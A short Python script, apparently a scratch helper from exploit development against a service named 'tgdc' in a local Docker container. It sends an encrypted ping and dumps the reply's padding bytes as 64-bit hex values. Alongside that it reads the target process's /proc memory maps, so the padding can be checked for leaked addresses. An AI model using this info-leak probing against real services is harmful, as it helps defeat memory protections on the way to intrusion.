import sys, struct, time, subprocess
exec(open("leak.py").read().split("best = b")[0])
s.send_encrypted(i32(C["ping"]) + i64(1)); a = s.recv_encrypted()
out = subprocess.run(["docker","exec","rb","sh","-c","for p in /proc/[0-9]*; do grep -q /usr/local/bin/tgdc $p/maps 2>/dev/null && grep -vE \"krb|gss|tirpc|nsl|wrap|keyutils|com_err|resolv|ssl\" $p/maps; done"],capture_output=True,text=True).stdout
print(out)
p=a["padding"]
for o in range(0, len(p)-7, 8): print(hex(o), hex(struct.unpack_from("<Q",p,o)[0]))
